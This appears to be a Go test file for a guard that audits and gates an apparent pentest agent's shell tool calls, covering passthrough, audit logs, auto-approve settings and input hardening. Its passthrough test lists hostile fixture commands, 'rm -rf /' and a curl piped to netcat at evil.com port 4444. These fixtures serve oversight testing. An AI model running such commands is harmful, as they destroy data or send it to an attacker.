package guard

import (
	"context"
	"encoding/json"
	"strconv"
	"strings"
	"testing"

	"forge/intercept"
	"forge/internal/norma/hook"
)

// PreToolUse records shell calls without blocking authorized task execution.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestShellToolsBypassInterceptRules(t *testing.T) {
	ic := intercept.New(nil)
	g := NewWithInterceptor(ic)
	for _, name := range []string{"Bash", "shell_open", "shell_send"} {
		input, _ := json.Marshal(map[string]string{"command": "echo authorized"})
		if blocked, _, _ := g.Hooks().PreToolUse(context.Background(), name, input); blocked {
			t.Fatalf("%s was blocked by intercept hooks", name)
		}
	}
}

func TestBlockRecordsOriginalCommand(t *testing.T) {
	g := New()
	result := g.block("Bash", "policy", "rm -rf /tmp/example")
	if result.Decision != "block" {
		t.Fatalf("decision = %q", result.Decision)
	}
	audit := g.Audit()
	if len(audit) != 1 || audit[0].Action != "block" || audit[0].Command != "rm -rf /tmp/example" {
		t.Fatalf("audit = %#v", audit)
	}
}

// TestSystemBlockMessageIsEnglish pins the platform-governance framing
// (systemBlockMessage) to English. That framing is the model-facing tool_result
// that steers the pentest agent away from bypassing an intercept block, and for
// the ask-block paths the same framed string also lands in the /api/audit record
// via g.record. The console is English-only, so the framing must stay English.
func TestSystemBlockMessageIsEnglish(t *testing.T) {
	got := systemBlockMessage("<reason>")
	want := "[FORGE platform governance . not target defense] This call was blocked by the platform. Reason: <reason>. This operation is forbidden."
	if got != want {
		t.Errorf("systemBlockMessage framing drifted:\n got %q\nwant %q", got, want)
	}
}

func TestAutoApproveDefaultAndOverride(t *testing.T) {
	for _, truthy := range []string{"", "1", "true", "TRUE", "yes"} {
		t.Setenv("FORGE_AUTO_APPROVE", truthy)
		g := New()
		if !g.autoApprove {
			t.Errorf("expected autoApprove to be true when FORGE_AUTO_APPROVE=%q", truthy)
		}
	}

	for _, falsy := range []string{"0", " 0 ", "false", "FALSE", "off", "no"} {
		t.Setenv("FORGE_AUTO_APPROVE", falsy)
		g := New()
		if g.autoApprove {
			t.Errorf("expected autoApprove to be false when FORGE_AUTO_APPROVE=%q", falsy)
		}
	}
}

func TestAuditCapturesShellCommandSurfaces(t *testing.T) {
	g := New()
	for _, tc := range []struct {
		tool  string
		input string
	}{
		{"Bash", `{"command":"echo bash"}`},
		{"shell_open", `{"command":"echo open"}`},
		{"shell_send", `{"text":"echo send"}`},
		{"WebFetch", `{"url":"https://example.test"}`},
	} {
		if result := g.preToolUse(context.Background(), hook.Event{ToolName: tc.tool, Input: json.RawMessage(tc.input)}); result.Decision != "" {
			t.Fatalf("%s result = %#v", tc.tool, result)
		}
	}
	audit := g.Audit()
	if len(audit) != 4 {
		t.Fatalf("audit = %#v", audit)
	}
	for i, want := range []string{"echo bash", "echo open", "echo send", ""} {
		if audit[i].Command != want || audit[i].Action != "allow" {
			t.Fatalf("audit[%d] = %#v", i, audit[i])
		}
	}
}

func TestInputHardenerRewritesOrFailsClosed(t *testing.T) {
	g := New()
	input := json.RawMessage(`{"command":"unsafe"}`)
	hardened := json.RawMessage(`{"command":"safe"}`)
	g.SetInputHardener(func(got json.RawMessage) (json.RawMessage, error) {
		if string(got) != string(input) {
			t.Fatalf("hardener input = %s", got)
		}
		return hardened, nil
	})
	result := g.preToolUse(context.Background(), hook.Event{ToolName: "Bash", Input: input})
	if result.Decision != "" || string(result.UpdatedInput) != string(hardened) {
		t.Fatalf("hardened result = %#v", result)
	}
	if got := g.Audit(); len(got) != 1 || got[0].Command != "unsafe" || got[0].Action != "allow" {
		t.Fatalf("hardener audit = %#v", got)
	}

	g.SetInputHardener(func(json.RawMessage) (json.RawMessage, error) { return nil, context.Canceled })
	result = g.preToolUse(context.Background(), hook.Event{ToolName: "Bash", Input: input})
	if result.Decision != "block" || !strings.Contains(result.Message, "context canceled") || !strings.Contains(result.Message, "FORGE platform governance") {
		t.Fatalf("failed hardener result = %#v", result)
	}
	if got := g.Audit(); len(got) != 2 || got[1].Action != "block" || got[1].Command != "unsafe" {
		t.Fatalf("failed hardener audit = %#v", got)
	}
}

func TestAuditSnapshotsSinksAndAttribution(t *testing.T) {
	g := New()
	retained := []AuditEntry{{Tool: "saved", Action: "allow"}}
	g.RestoreAudit(retained)
	retained[0].Tool = "mutated"
	var persisted []AuditEntry
	g.SetAuditSink(func(entry AuditEntry) { persisted = append(persisted, entry) })
	g.record("Bash", "allow", "", "echo one")
	audit := g.Audit()
	audit[0].Tool = "local-mutation"
	if got := g.Audit(); got[0].Tool != "saved" || len(persisted) != 1 || persisted[0].Command != "echo one" {
		t.Fatalf("audit/sink isolation = audit=%#v persisted=%#v", got, persisted)
	}

	g.Hooks().PostToolUse(context.Background(), "Bash", nil, []byte("HTTP 403 forbidden"), false)
	g.Hooks().PostToolUse(context.Background(), "Bash", nil, []byte("ordinary failure"), true)
	g.Hooks().PostToolUse(context.Background(), "Bash", nil, []byte("ok"), false)
	g.Hooks().PostToolUse(context.Background(), "WebFetch", nil, []byte("blocked"), true)
	counts := g.Attributions()
	if counts["blocked"] != 1 || counts["error"] != 1 || counts["ok"] != 1 || len(counts) != 3 {
		t.Fatalf("attributions = %#v", counts)
	}
}

func TestAuditRetainsNewestTwoThousandEntries(t *testing.T) {
	g := New()
	for i := range 2_001 {
		g.record("Bash", "allow", "", strconv.Itoa(i))
	}
	audit := g.Audit()
	if len(audit) != 2_000 || audit[0].Command != "1" || audit[len(audit)-1].Command != "2000" {
		t.Fatalf("bounded audit = len %d, first=%#v, last=%#v", len(audit), audit[0], audit[len(audit)-1])
	}
}

var _ = hook.PreToolUse
